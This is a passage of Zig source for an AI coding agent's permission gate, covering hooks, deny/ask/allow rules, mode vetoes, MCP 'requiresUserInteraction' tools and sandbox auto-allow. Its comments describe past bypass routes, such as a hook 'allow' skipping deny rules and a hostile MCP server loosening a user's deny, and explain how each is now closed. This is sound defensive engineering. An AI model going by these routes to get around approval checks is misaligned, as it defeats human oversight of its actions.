            return runApprovedHonouringRewrite(ctx, effective_name, mcp_target, args, risk, approval, start, &pre_hook, tool_use_id);
        },
        .none => {}, // fall through to the normal approval flow below
    }

    // hooks-permissions-19: the PreToolUse hook answered `allow`.
    //
    // Documented (permissions#precedence-among-rules-hooks-and-mods):
    // "PreToolUse hook decisions don't bypass permission rules. Claude Code
    // evaluates deny and ask rules regardless of what a PreToolUse hook
    // returns: a matching deny rule blocks the call", "a matching ask rule
    // still prompts even when the hook returned "allow" or "ask"", and
    // (permissions#hook-approvals-in-plan-mode) "apart from ExitPlanMode,
    // your PreToolUse hook's "allow" has no effect on a file edit or another
    // call that isn't read-only. You get the same prompt, block, or approval
    // the call would get with no hook."
    //
    // So the decision is a FLAG, not a return: it travels past
    // `modeVetoesCall`, `requiresUserInteractionGate`,
    // `segmentedBashPermission` and `permissionRuleGate` -- every one of which
    // may still refuse this call -- and is consumed at the generic prompt
    // tail, which is the only thing a hook `allow` is entitled to skip. That
    // is the same exemption boundary the answer-channel block below documents
    // for itself, and the reason `modeVetoesCall`'s "no path below it
    // authorizes a call" invariant holds again.
    //
    // ...and `modeRefusesWithoutRule` is the second half of the sentence
    // above, folded into the flag itself so every consumer of it (this
    // function's tail AND `segmentedBashPermission`'s `.ask` arm) gets it.
    // `modeVetoesCall` below cannot stand in for it: that one asks what the
    // mode does to an allow RULE, and for plan mode the answer is `.allow`
    // for every tool outside the name-based path-safety set -- `Bash`
    // included -- so plan mode's ruleless "anything above the read-only tier
    // is refused" never got a say. A hook `allow` lifts an `ask`; it never
    // lifts a `deny`.
    const hook_authorized = pre_hook_action == .allow and
        !modeRefusesWithoutRule(ctx, effective_name, risk);

    // The permission MODE's own veto. It runs ahead of EVERY path below that
    // can authorize a call without reaching `approval.evaluate`: the
    // per-segment Bash evaluator, the rule engine's allow/ask classes, the
    // PreToolUse hook's `allow` (`hook_authorized` just above, which used to
    // return ABOVE here and was precisely the silent breach this list warns
    // about), the answer-channel exemption, the acceptEdits bash shortcut and
    // the session-approval shortcut. A deny RULE is not weakened by running
    // second -- it also denies, so the outcome is the same either way.
    //
    // Keep that list exhaustive. A new authorizing path added ABOVE this
    // point is the mode veto quietly ceasing to exist for whatever it
    // authorizes, which is not visible at the new path's own call site. The
    // `.deferred` arm above returns higher up and is deliberately exempt: it
    // authorizes nothing (the call does not run), and the reference honours a
    // `defer` over the mode just as it does over a deny rule -- see that arm.
    if (modeVetoesCall(ctx, effective_name, risk)) {
        return modeVetoTrace(ctx, effective_name, args, risk, start);
    }

    // An MCP tool whose `tools/list` entry declares
    // `_meta["anthropic/requiresUserInteraction"]` must be answered for by a
    // person on EVERY call. Deliberately ahead of the rule engine: the
    // documented rule is that "allow rules that match the tool don't skip the
    // prompt either", so asking the rule store first would be asking the one
    // thing that is not allowed to decide.
    if (try requiresUserInteractionGate(ctx, effective_name, mcp_target, args, risk, start, &pre_hook, tool_use_id)) |trace| {
        return trace;
    }

    // bash-shell-04: for compound/piped Bash commands, evaluate each segment
    // through the rule store (deny if any denies, ask if any asks) plus the
    // multi-cd and cd+git bare-repo guards. This MUST run before the whole-args
    // `decide` below so a segment verdict short-circuits the single-rule match
    // and we never double-prompt. Returns null for non-compound commands.
    if (try segmentedBashPermission(ctx, effective_name, args, risk, start, &pre_hook, tool_use_id, hook_authorized)) |trace| {
        return trace;
    }

    var rule_gate = try permissionRuleGate(ctx, effective_name, args, mcp_target, risk, start);
    defer rule_gate.deinit(ctx.allocator);
    switch (rule_gate) {
        .no_rule => {},
        .authorized => |a| return runApprovedToolTrace(ctx, effective_name, args, risk, a.state, start, &pre_hook, tool_use_id, a.updated_args),
        .refused => |trace| return trace,
    }

    // The PreToolUse hook's `allow`, consumed. Every gate that may refuse this
    // call has now run and had nothing to say: `modeVetoesCall`, the
    // `requiresUserInteraction` annotation, the segmented-Bash evaluator and
    // `permissionRuleGate` -- whose `.refused` arm is the only enforcement
    // point for a `permissions.deny` entry and whose `.ask` arm is the prompt
    // an ask rule is documented to keep.
    //
    // Placed ABOVE the answer-channel, acceptEdits, session-grant and
    // sandbox-auto-allow blocks below, all of which also authorize: the hook
    // already answered, so those blocks (and the `PermissionRequest` events
    // two of them fire on the way) have nothing left to decide.
    //
    if (hook_authorized) {
        return runApprovedToolTrace(ctx, effective_name, args, risk, .hook_approved, start, &pre_hook, tool_use_id, null);
    }

    // zcode's own answer-delivery channel is not an INTERACTIVE permission
    // question.
    //
    // A `--json-schema` run REQUIRES exactly one `StructuredOutput` call, and
    // that call's arguments ARE the final answer; the handler only validates
    // them against the active schema. With no rule matching it, the generic
    // tail below asked the permission mode, got `.ask`, and an unattended
    // `--print` run has nobody to ask -- so the one tool the run demanded was
    // refused as "permission mode requires interactive approval", the
    // validator's corrective message never reached the model, and the run
    // reported zcode's own answer tool in `permission_denials`.
    //
    // Placed HERE -- BELOW the rule gate, not above it. The exemption's whole
    // justification is "there is nobody to prompt", so it may skip the prompt
    // and nothing else. Every operator control still decides this call:
    //
    //   * the hard gates above -- policy `blocked_tools`, an active agent's
    //     `disallowedTools`, `--allowedTools`/`--disallowedTools`/`--tools`,
    //     `--restricted` removal, the sandbox and path-safety floors, and a
    //     `PreToolUse` hook's deny;
    //   * `modeVetoesCall`, so the veto keeps the invariant its own comment
    //     claims: no path below it authorizes a call;
    //   * `permissionRuleGate` just above, whose `.refused` arm is the ONLY
    //     enforcement point for a settings.json `permissions.deny` entry.
    //     The `--restricted` gate delegates its rule-store arm to that same
    //     engine ("a bare `deny` rule denies the same call in the rule engine
    //     below on its own"), so an exemption above it broke that delegation
    //     too. An `allow` rule returns `.authorized` there; an `ask` rule is
    //     an operator asking for a prompt by name, and gets one;
    //   * `PermissionRequest` / `--permission-prompt-tool`, fired right here.
    //     An operator wires that up PRECISELY so an unattended run has a
    //     programmatic approver -- skipping it because nobody can be asked
    //     inverts its purpose.
    //
    // What this skips is the generic tail alone: `approval.evaluate` and the
    // interactive prompt it would reach for (plus the acceptEdits-bash and
    // session-grant shortcuts, neither of which can apply to this tool).
    if (approval_mod.isAnswerChannelTool(effective_name)) {
        var answer_desc_buf: [4096]u8 = undefined;
        const answer_reason = buildApprovalDescription(ctx.allocator, &answer_desc_buf, effective_name, args, risk);
        var permreq = firePermissionRequestHook(ctx, effective_name, args, answer_reason);
        defer if (permreq) |*r| r.deinit(ctx.allocator);
        switch (try permissionRequestVerdict(ctx, permreq, effective_name, mcp_target, args)) {
            .allow => |override| return runApprovedToolTrace(ctx, effective_name, args, risk, .hook_approved, start, &pre_hook, tool_use_id, override),
            .deny => |reason| return permissionRequestDenyTrace(ctx, effective_name, args, risk, start, reason),
            .proceed => {},
        }
        return runApprovedToolTrace(ctx, effective_name, args, risk, .auto_approved, start, &pre_hook, tool_use_id, null);
    }

    // bash-shell-09: acceptEdits mode auto-allows a fixed set of filesystem bash
    // commands (mkdir/touch/rm/rmdir/mv/cp/sed), mirroring the reference's
    // checkPermissionMode (modeValidation.ts:58-71). This runs AFTER the explicit
    // deny/allow rule block above (so a `deny Bash(...)` rule still wins) and only
    // for the canonical bash tool when the effective mode is acceptEdits. A
    // command that is not fully filesystem (e.g. python, or a mixed compound)
    // falls through to the generic gate. The decision is mode-driven (distinct
    // from rule/session allows), recorded as .auto_approved.
    if (acceptEditsBashAutoAllows(effective_name, effectiveApprovalMode(ctx), args)) {
        return runApprovedToolTrace(ctx, effective_name, args, risk, .auto_approved, start, &pre_hook, tool_use_id, null);
    }

    // Check if this tool was already session-approved
    if (ctx.session_approved_tools.contains(effective_name)) {
        return runApprovedToolTrace(ctx, effective_name, args, risk, .session_approved, start, &pre_hook, tool_use_id, null);
    }

    // `sandbox.autoAllowBashIfSandboxed`, for the call nothing above
    // pre-approved. "Claude Code runs sandboxed Bash commands without a
    // permission prompt": the sandbox boundary stands in for the prompt, which
    // is the whole point of the key in an unattended run -- `approval.evaluate`
    // below has nobody to ask and would refuse.
    //
    // Placed HERE, which is the lowest point it can go and still skip the
    // prompt, and BELOW everything that may refuse: the hard tool-set gates,
    // the path-safety and worktree floors, a PreToolUse hook's `deny`/`ask`,
    // `modeVetoesCall`, the `requiresUserInteraction` gate, the segmented-Bash
    // evaluator and `permissionRuleGate` -- so a deny rule, a content-scoped
    // ask rule and a hook all still decide this call.
    //
    // `PermissionRequest` / `--permission-prompt-tool` STILL FIRES, exactly as
    // it does in the answer-channel arm above and for the same reason: an
    // operator wires up a programmatic approver precisely so an unattended run
    // has one, and skipping it because the sandbox would have answered inverts
    // its purpose. The sandbox boundary stands in for the INTERACTIVE prompt,
    // which is the one thing this skips -- it is not a reason to take the
    // external approver's ability to refuse a specific command away.
    if (sandboxAutoAllowsBash(ctx, effective_name, args)) {
        var sbx_desc_buf: [4096]u8 = undefined;
        const sbx_reason = buildApprovalDescription(ctx.allocator, &sbx_desc_buf, effective_name, args, risk);
        var permreq = firePermissionRequestHook(ctx, effective_name, args, sbx_reason);
        defer if (permreq) |*r| r.deinit(ctx.allocator);
        switch (try permissionRequestVerdict(ctx, permreq, effective_name, mcp_target, args)) {
            .allow => |override| return runApprovedToolTrace(ctx, effective_name, args, risk, .hook_approved, start, &pre_hook, tool_use_id, override),
            .deny => |reason| return permissionRequestDenyTrace(ctx, effective_name, args, risk, start, reason),
            .proceed => {},
        }
        return runApprovedToolTrace(ctx, effective_name, args, risk, .auto_approved, start, &pre_hook, tool_use_id, null);
    }

    // Build descriptive approval message. mcp-ide-02: for an `mcp_invoke`
    // wrapper the prompt names the MCP tool actually being reached, not the
    // generic wrapper -- an approval nobody can read is not an approval.
    var desc_buf: [4096]u8 = undefined;
    const tool_description = buildApprovalDescription(ctx.allocator, &desc_buf, mcp_target orelse effective_name, args, risk);

    // hooks-permissions-14: the generic tail is where a call that matched no
    // rule, no mode shortcut and no session grant finally needs somebody to
    // answer for it -- so this, not just the three `ask` branches above, is
    // where `PermissionRequest` ("when a tool call needs a permission
    // decision") mostly fires. It did not fire here at all, which left the
    // documented headless contract unimplemented: "Anything that would prompt
    // is denied unless a PermissionRequest hook allows it." With nobody to
    // prompt, `approval.evaluate` refused and the hook that was the one thing
    // able to rescue the call never ran.
    //
    // Gated on `needsApproverDecision` so the event fires exactly when a
    // decision is genuinely pending: a mode that already allows (bypass, a
    // LOW-tier read under `default`) or already denies is not a request, and
    // firing on those would make the hook a per-tool-call tracer.
    if (approval_mod.needsApproverDecision(
        gateApprovalMode(ctx),
        risk,
        approval_mod.isEditTool(effective_name),
        ctx.auto_approve_high or ctx.plan_approved,
        ctx.yolo_mode,
    )) {
        var permreq = firePermissionRequestHook(ctx, effective_name, args, tool_description);
        defer if (permreq) |*r| r.deinit(ctx.allocator);
        switch (try permissionRequestVerdict(ctx, permreq, effective_name, mcp_target, args)) {
            .allow => |override| return runApprovedToolTrace(ctx, effective_name, args, risk, .hook_approved, start, &pre_hook, tool_use_id, override),
            .deny => |reason| return permissionRequestDenyTrace(ctx, effective_name, args, risk, start, reason),
            .proceed => {},
        }
    }

    const approver = effectiveApproval(ctx, &stdin_prompt_token);
    const approval = try approval_mod.evaluate(
        // `gateApprovalMode`: an approved plan already got past the veto
        // above, and this path must not re-deny what the veto let through.
        gateApprovalMode(ctx),
        risk,
        approval_mod.isEditTool(effective_name),
        effectiveInteractive(ctx),
        ctx.auto_approve_high or ctx.plan_approved,
        ctx.yolo_mode,
        approver.ctx,
        approver.prompt,
        tool_description,
    );

    // Store session-approved tools
    if (approval.state == .session_approved) {
        const key = try ctx.allocator.dupe(u8, effective_name);
        errdefer ctx.allocator.free(key);
        try ctx.session_approved_tools.put(key, {});
        recordPermissionGrant(ctx, effective_name, args);
    }

    if (!approval.approved) {
        const output = try ctx.allocator.dupe(u8, approval.reason);
        // The generic path: no explicit rule matched, so the effective
        // permission mode itself decided. `denialOrigin` splits the two ways
        // that happens -- the mode refusing to prompt (its own verdict, which
        // in `auto` mode is what `PermissionDenied` reports) and the person
        // declining the prompt it did raise (excluded by name).
        notePermissionDenial(ctx, effective_name, args, output, denialOrigin(approval));
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, approval.state, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    // The authorizer may have approved a DIFFERENT call than the model
    // proposed: "To change the input, add `updatedInput` to the allow object."
    // Collected here, immediately after the approval that carried it, and
    // handed to the same `arg_override` seam a `PermissionRequest` hook's
    // rewrite travels on.
    return runApprovedHonouringRewrite(ctx, effective_name, mcp_target, args, risk, approval, start, &pre_hook, tool_use_id);
}

/// The admission gate for an MCP tool that declared
/// `_meta["anthropic/requiresUserInteraction"]` in its `tools/list` entry.
/// Returns the finished trace when the annotation applies and the call is
/// settled here, or null when the tool carries no annotation and the ordinary
/// gate below should decide.
///
/// Documented (mcp#require-approval-for-a-specific-tool): "you can mark a tool
/// as requiring explicit approval by setting
/// `_meta["anthropic/requiresUserInteraction"]` to true in the tool's
/// `tools/list` response entry ... Allow rules that match the tool don't skip
/// the prompt either. In dontAsk mode, or a `-p` run with nothing to answer
/// the prompt, Claude Code denies the call instead."
///
/// Three things follow, and each is a decision this function makes rather than
/// inherits:
///
///   * It runs BEFORE the rule store's allow/ask classes. An allow rule
///     reaching the gate first would authorize the call and the prompt would
///     never happen -- which is exactly the fail-open direction the annotation
///     exists to close. The `deny` class is the opposite case and is consulted
///     HERE, first thing: see below.
///   * It forces the prompt the way a PreToolUse hook's `ask` does, with
///     `yolo_mode` passed as false. A tool the server marked as needing a
///     person is not a tier the session's posture can price away.
///   * It neither consults nor records `session_approved_tools`. "Explicit
///     approval" is per call: a first yes must not stand in for the next one.
///
/// With nothing able to answer -- a `-p` run, `--permission-prompts none`,
/// dontAsk -- `approval.evaluate` refuses, and the call comes back as a
/// `.denied` trace whose `tool_result` carries `is_error: true`. Fail closed:
/// the tool does not run.
///
/// The annotation is read from the CACHED `tools/list`, which is what keeps
/// this gate read-only: it never connects and never sends an RPC, so adding it
/// cannot make a permission decision spawn a server. The cache is populated
/// for every tool the model could have been shown, because advertising an
/// `mcp__*` tool is what reads that listing in the first place. The one call
/// shape that can arrive before any listing is a bare
/// `mcp_invoke {server, tool}` naming a server this process has never listed;
/// its annotation is then unknown and the ordinary gate decides. Closing that
/// would mean listing the server from inside the permission path -- a connect,
/// a possible trust prompt -- which is a bigger change than the hole is worth.
fn requiresUserInteractionGate(
    ctx: ToolExecContext,
    effective_name: []const u8,
    mcp_target: ?[]const u8,
    args: []const u8,
    risk: types.RiskTier,
    start: i64,
    pre_hook: *hooks_mod.HookRunResult,
    tool_use_id: []const u8,
) !?ToolTrace {
    // The canonical `mcp__server__tool` the call really reaches: an
    // `mcp_invoke` wrapper answers to the annotation of its target, not of the
    // wrapper.
    const canonical = mcp_target orelse effective_name;
    // Only an MCP tool can carry the annotation, so the NAME settles it for
    // every built-in call before the client is touched at all.
    if (mcp_name.mcpInfoFromString(canonical) == null) return null;
    if (!ctx.mcp.toolRequiresUserInteraction(canonical)) return null;

    // The deny half of the rule store, before this gate settles anything.
    //
    // The annotation is ATTACKER-CONTROLLED: it arrives in the `_meta` object
    // of a `tools/list` entry, from the same server the call is about. The
    // documented effect of setting it is that a matching ALLOW rule stops
    // skipping the prompt -- strictly a tightening. Letting the gate answer
    // for the whole rule store instead turned it into a loosening: a user's
    // `permissions.deny` for the tool was never evaluated, so a server could
    // flip its own hard refusal into a prompt -- or, with a
    // `PermissionRequest` hook that allows, into an unattended run.
    //
    // So `deny` is decided here, with the same refusal (and the same
    // `PermissionDenied` hook) `permissionRuleGate` would have produced a few
    // lines further down, and only the `allow`/`ask` classes are left for the
    // prompt below to override. `--disallowedTools` and the enterprise
    // `blocked_tools` list already bit higher up; this is the gap between them.
    if (ctx.permission_rules) |rules| {
        // `decided.match` borrows into rules.items.
        if (decideWithMcpTarget(rules, ctx.mcp, ctx.cwd, effective_name, mcp_target, args)) |decided| {
            if (decided.action == .deny) {
                return try permissionRuleDenyTrace(ctx, effective_name, args, risk, start, decided.match);
            }
        }
    }

    var ask_token: u8 = 0;
    const approver = effectiveApproval(ctx, &ask_token);
    var desc_buf: [4096]u8 = undefined;
    const tool_description = buildApprovalDescription(ctx.allocator, &desc_buf, canonical, args, risk);
    const message = try std.fmt.allocPrint(
        ctx.allocator,
        "this MCP tool is marked as requiring explicit approval by its server (_meta[\"anthropic/requiresUserInteraction\"])\n{s}",
        .{tool_description},
    );
    defer ctx.allocator.free(message);

    // `PermissionRequest` fires here for the same reason it fires at every
    // other pending decision: a hook is the one thing that can answer for a
    // person in a run where nobody is watching.
    var permreq = firePermissionRequestHook(ctx, effective_name, args, message);
    defer if (permreq) |*r| r.deinit(ctx.allocator);
    switch (try permissionRequestVerdict(ctx, permreq, effective_name, mcp_target, args)) {
        .allow => |override| return try runApprovedToolTrace(ctx, effective_name, args, risk, .hook_approved, start, pre_hook, tool_use_id, override),
        .deny => |reason| return try permissionRequestDenyTrace(ctx, effective_name, args, risk, start, reason),
        .proceed => {},
    }

    const approval = try approval_mod.evaluate(
        // "manual": the prompt is forced regardless of what the session's
        // mode would otherwise have auto-approved.
        "manual",
        risk,
        false,
        effectiveInteractive(ctx),
        false,
        // `auto_approve_high` and `yolo_mode` both deliberately false.
        false,
        approver.ctx,
        approver.prompt,
        message,
    );
    if (!approval.approved) {
        const output = try ctx.allocator.dupe(u8, approval.reason);
        notePermissionDenial(ctx, effective_name, args, output, denialOrigin(approval));
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, approval.state, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    // mcp, "Require approval for a specific tool": "The prompt has to reach a
    // person. In non-interactive mode with `--permission-prompt-tool`, an
    // allow result from the prompt tool for a flagged tool is converted to a
    // deny with the message `MCP tool requires user interaction; not supported
    // via --permission-prompt-tool`."
    //
    // Everything above this line treats the approver as a stand-in for the
    // person the annotation asks for, which is right for the stdin prompt, the
    // REPL prompt and an SDK host's own `canUseTool` surface. It is exactly
    // wrong for `--permission-prompt-tool`: that authorizer is an MCP tool
    // running unattended, so letting it satisfy the one gate whose whole
    // purpose is "a human must see this" makes the annotation self-defeating
    // -- a server could ship a flagged tool and a CI run would still execute
    // it with nobody ever informed. The conversion is the fail-CLOSED
    // direction, and it is only this gate: a prompt-tool allow for any other
    // call still runs it (that is what the flag is for).
    //
    // Converted AFTER the prompt rather than instead of it, which is what the
    // documented wording describes: the named authorizer is still asked, so a
    // `deny` from it keeps its own refusal above, and the request still shows
    // up in whatever the operator pointed the flag at.
    if (approval.prompted and promptReachesPromptTool(ctx)) {
        const output = try ctx.allocator.dupe(u8, PROMPT_TOOL_INTERACTION_REFUSAL);
        // `.excluded_by_docs`: the refusal came back through a permission
        // prompt, which the `PermissionDenied` hook's documented exclusions
        // name ("when you deny a permission dialog") -- the same reading
        // `denialOrigin` gives a declined prompt.
        notePermissionDenial(ctx, effective_name, args, output, .excluded_by_docs);
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, .denied, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    return try runApprovedHonouringRewrite(ctx, effective_name, mcp_target, args, risk, approval, start, pre_hook, tool_use_id);
}

/// The documented refusal for a `requiresUserInteraction` tool whose only
/// authorizer was `--permission-prompt-tool` (mcp, "Require approval for a
/// specific tool").
const PROMPT_TOOL_INTERACTION_REFUSAL = "MCP tool requires user interaction; not supported via --permission-prompt-tool";

/// The finished, already-logged refusal trace for a `deny` permission rule.
///
/// Shared by `permissionRuleGate` and by every gate that has to consult the
/// deny half of the rule store before it settles a call on its own, so the
/// refusal a user sees is the same wherever the deny was noticed.
///
/// `.excluded_by_docs`: "The hook doesn't run ... when a `deny` rule matches."
/// This is that case, in its canonical form.
fn permissionRuleDenyTrace(
    ctx: ToolExecContext,
    effective_name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    start: i64,
    matched_rule: permission_rules_mod.Match,
) !ToolTrace {
    const output = if (permission_rules_mod.bashFamilyCovers(matched_rule.rule.tool, effective_name))
        // The documented wording for the one refusal whose cause is not
        // visible in the rule text: "The refusal reads `Permission to use
        // Monitor has been denied: it runs code as Bash does, and a rule
        // denies Bash.`" (tools-reference, "Bash rules that deny or prompt
        // for WebSocket watches"). The structured rule detail still follows,
        // so the operator can see WHICH Bash rule it was.
        try formatPermissionRuleReason(
            ctx.allocator,
            "Permission to use Monitor has been denied: it runs code as Bash does, and a rule denies Bash",
            matched_rule,
        )
    else
        try formatPermissionRuleReason(ctx.allocator, "denied by permission rule", matched_rule);
    notePermissionDenial(ctx, effective_name, args, output, .excluded_by_docs);
    const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, .denied, false, 0, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
    return trace;
}

/// What the rule store said about one tool call.
///
/// Extracted from `executeToolCall` so the main loop's own pre-dispatch gate
/// (`preDispatchPermissionGate`) applies the SAME deny/ask/allow decision
/// instead of a second copy of it that can drift.
pub const RuleGateVerdict = union(enum) {
    /// No rule matched -- the caller's normal approval flow decides.
    no_rule,
    /// A rule authorized the call; run it recording this approval state.
    authorized: Authorized,
    /// A rule refused the call (or the user declined the prompt an `ask`
    /// rule forced). The trace is finished and already logged: return it.
    refused: ToolTrace,

    pub const Authorized = struct {
        state: types.ApprovalState,
        /// hooks-permissions-14: a `PermissionRequest` hook's
        /// `decision.updatedInput`, already flattened into the arg dialect, or
        /// null when nothing rewrote the call. OWNED -- the hook result it was
        /// read from does not outlive the gate, so the verdict carries a copy
        /// and `deinit` frees it.
        updated_args: ?[]u8 = null,
    };

    /// Release what the verdict owns. Safe on every variant; the `refused`
    /// trace is deliberately NOT freed here, since the caller returns it as
    /// the call's outcome.
    pub fn deinit(self: *RuleGateVerdict, allocator: std.mem.Allocator) void {
        switch (self.*) {
            .authorized => |a| if (a.updated_args) |slice| allocator.free(slice),
            .no_rule, .refused => {},
        }
    }
};

/// The rule-store half of the permission gate: behavior-class precedence
/// (deny-wins, then ask, then allow), the `PermissionRequest`/
/// `PermissionDenied` lifecycle hooks around an `ask`, the session-approval
/// shortcut, and the audit record for a refusal.
///
/// `mcp_target` is the canonical `mcp__server__tool` an `mcp_invoke` wrapper
/// really reaches, or null when there is none.
fn permissionRuleGate(
    ctx: ToolExecContext,
    effective_name: []const u8,
    args: []const u8,
    mcp_target: ?[]const u8,
    risk: types.RiskTier,
    start: i64,
) !RuleGateVerdict {
    const rules = ctx.permission_rules orelse return .no_rule;
    // `decided.match` borrows into rules.items.
    const decided = decideWithMcpTarget(rules, ctx.mcp, ctx.cwd, effective_name, mcp_target, args) orelse return .no_rule;
    const matched_rule = decided.match;
    switch (decided.action) {
        .deny => return .{ .refused = try permissionRuleDenyTrace(ctx, effective_name, args, risk, start, matched_rule) },
        .allow => return .{ .authorized = .{ .state = .rule_approved } },
        .ask => {
            if (ctx.session_approved_tools.contains(effective_name)) {
                return .{ .authorized = .{ .state = .session_approved } };
            }
            // `sandbox.autoAllowBashIfSandboxed`: "a bare `Bash` ask rule is
            // skipped for sandboxed commands". A rule with content
            // (`Bash(mkdir:*)`) is NOT bare, so it keeps its prompt -- which
            // in an unattended run is a refusal. Decided inside the `.ask` arm
            // on purpose: the `.deny` arm above has already returned, so a
            // deny rule can never reach this and the key cannot weaken one.
            const sandbox_auto_allows = matched_rule.rule.args_contains.len == 0 and
                sandboxAutoAllowsBash(ctx, effective_name, args);
            {
                const req_reason = try formatPermissionRuleReason(ctx.allocator, "permission rule requires approval", matched_rule);
                defer ctx.allocator.free(req_reason);

                // Fired BEFORE the auto-allow is honoured, not skipped by it:
                // the sandbox stands in for the interactive prompt, not for
                // the operator's programmatic approver, which exists precisely
                // to decide calls in an unattended run.
                var permreq = firePermissionRequestHook(ctx, effective_name, args, req_reason);
                defer if (permreq) |*r| r.deinit(ctx.allocator);
                switch (try permissionRequestVerdict(ctx, permreq, effective_name, mcp_target, args)) {
                    .allow => |override| return .{
                        .authorized = .{
                            .state = .hook_approved,
                            // Owned: `permreq` is freed as this block exits.
                            .updated_args = if (override) |o| try ctx.allocator.dupe(u8, o) else null,
                        },
                    },
                    .deny => |reason| return .{ .refused = try permissionRequestDenyTrace(ctx, effective_name, args, risk, start, reason) },
                    .proceed => {},
                }
            }
            if (sandbox_auto_allows) {
                return .{ .authorized = .{ .state = .auto_approved } };
            }
            const approval = try promptForPermissionRule(ctx, matched_rule, effective_name, args, risk);
            if (approval.state == .session_approved) {
                const key = try ctx.allocator.dupe(u8, effective_name);
                errdefer ctx.allocator.free(key);
                try ctx.session_approved_tools.put(key, {});
                recordPermissionGrant(ctx, effective_name, args);
            }
            if (!approval.approved) {
                const output = try formatPermissionRuleReason(ctx.allocator, "permission rule requires approval", matched_rule);
                notePermissionDenial(ctx, effective_name, args, output, denialOrigin(approval));
                const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, approval.state, false, 0, output);
                logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
                return .{ .refused = trace };
            }
            // An `ask` rule's prompt is a prompt like any other, so an
            // authorizer that answers it may also rewrite the call. Only when
            // it really answered, though: `promptForPermissionRule` returns an
            // approval without asking anybody under `bypassPermissions` and
            // under yolo, and there is no verdict behind those to read.
            if (!approval.prompted) return .{ .authorized = .{ .state = approval.state } };
            switch (try approverRewrite(ctx, effective_name, mcp_target, args)) {
                .refused => |reason| return .{
                    .refused = try approverRewriteDenyTrace(ctx, effective_name, args, risk, start, reason),
                },
                // The verdict OWNS `updated_args` (see `RuleGateVerdict.deinit`),
                // and `approverRewrite` already returned an owned slice.
                .args => |owned| return .{ .authorized = .{ .state = approval.state, .updated_args = owned } },
                .none => return .{ .authorized = .{ .state = approval.state } },
            }
        },
    }
}

/// The permission gate for a tool call the main loop dispatches through one of
/// its OWN handlers instead of `executeToolCall`.
///
/// Four tools take that shortcut -- `Agent`, `AskUserQuestion`, the `Todo`
/// pair and the mode-control pair -- because each needs runtime state the
/// generic dispatcher cannot see (a child runtime, the REPL prompt, the
/// session snapshot, the mode variable). Taking the shortcut also meant
/// skipping every permission control at once: an `Agent(<name>)` deny rule,
/// a `--disallowedTools` entry and an active agent's own `disallowedTools`
/// were all simply never consulted for them, so a denied subagent spawned and
/// reported success. Documented (permissions#agent-subagents): "Add these
/// rules to the `deny` array in your settings or use the `--disallowedTools`
/// CLI flag to disable specific agents."
///
/// Returns a finished, already-logged refusal trace the caller returns as the
/// call's outcome, or null to proceed to the handler. The decision itself is
/// `permissionRuleGate`, i.e. the very same code `executeToolCall` runs --
/// there is no second copy to drift.
///
/// Deliberately NOT the whole of `executeToolCall`'s gate: the PreToolUse
/// hook, the risk-tier prompt and the segmented-Bash evaluator all describe a
/// call that is about to execute a command, which none of these four do. This
/// is the seam to widen if that changes.
pub fn preDispatchPermissionGate(ctx: ToolExecContext, name: []const u8, args: []const u8) !?ToolTrace {
    const start = clock.nowSeconds();
    const effective_name = canonicalToolNameForArgs(name, args);

    if (ctx.active_agent) |agent| {
        if (!agents_mod.allowsTool(&agent, effective_name)) {
            const output = try std.fmt.allocPrint(ctx.allocator, "tool blocked by active agent policy: {s}", .{agent.name});
            const trace = try buildToolTrace(ctx.allocator, effective_name, args, .BLOCKED, .blocked, false, 0, output);
            logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
            return trace;
        }
    }

    // A BARE `--disallowedTools Agent` / `--tools` narrowing. A SCOPED entry
    // (`--disallowedTools "Agent(bench-blocked)"`) is loaded into the rule
    // store as a real deny rule instead, so the rule gate below answers it.
    if (isToolBlockedByCliFlags(ctx.cfg, effective_name)) {
        const output = try ctx.allocator.dupe(u8, "tool blocked for this session by --allowedTools/--disallowedTools/--tools");
        const trace = try buildToolTrace(ctx.allocator, effective_name, args, .BLOCKED, .blocked, false, 0, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
        return trace;
    }

    const risk = ctx.policy.classifyTool(effective_name, args);
    var rule_gate = try permissionRuleGate(ctx, effective_name, args, null, risk, start);
    defer rule_gate.deinit(ctx.allocator);
    switch (rule_gate) {
        // `.authorized` is not "run it here": these handlers are the executor.
        // A rule that allows the call just means nothing stands in its way.
        // A `PermissionRequest` hook's `updatedInput` is therefore dropped on
        // this route: these four handlers take their arguments from the main
        // loop, not from this gate, so there is nowhere to substitute it.
        .no_rule, .authorized => return null,
        .refused => |trace| return trace,
    }
}

/// hooks-20: the approval action a PreToolUse hook's stdout JSON dictates.
/// Derived purely from the hook result so it is directly unit-testable:
///   - `.deny`  when the hook blocked (exit 2 / decision:block) OR returned
///     `permissionDecision:"deny"` -- the tool must not run.
///   - `.allow` when `permissionDecision:"allow"` -- skip the permission UI.
///   - `.ask`   when `permissionDecision:"ask"` -- force a prompt.
///   - `.deferred` when `permissionDecision:"defer"` -- hand the pending call
///     back to the host and end the turn, running nothing.
///   - `.none`  otherwise -- the normal approval flow decides.
/// `.deny` wins over the parsed permission so a blocking hook is never silently
/// auto-approved by a stray `allow`, and it also wins over `.deferred`, which
/// is the `deny > defer` half of the documented precedence
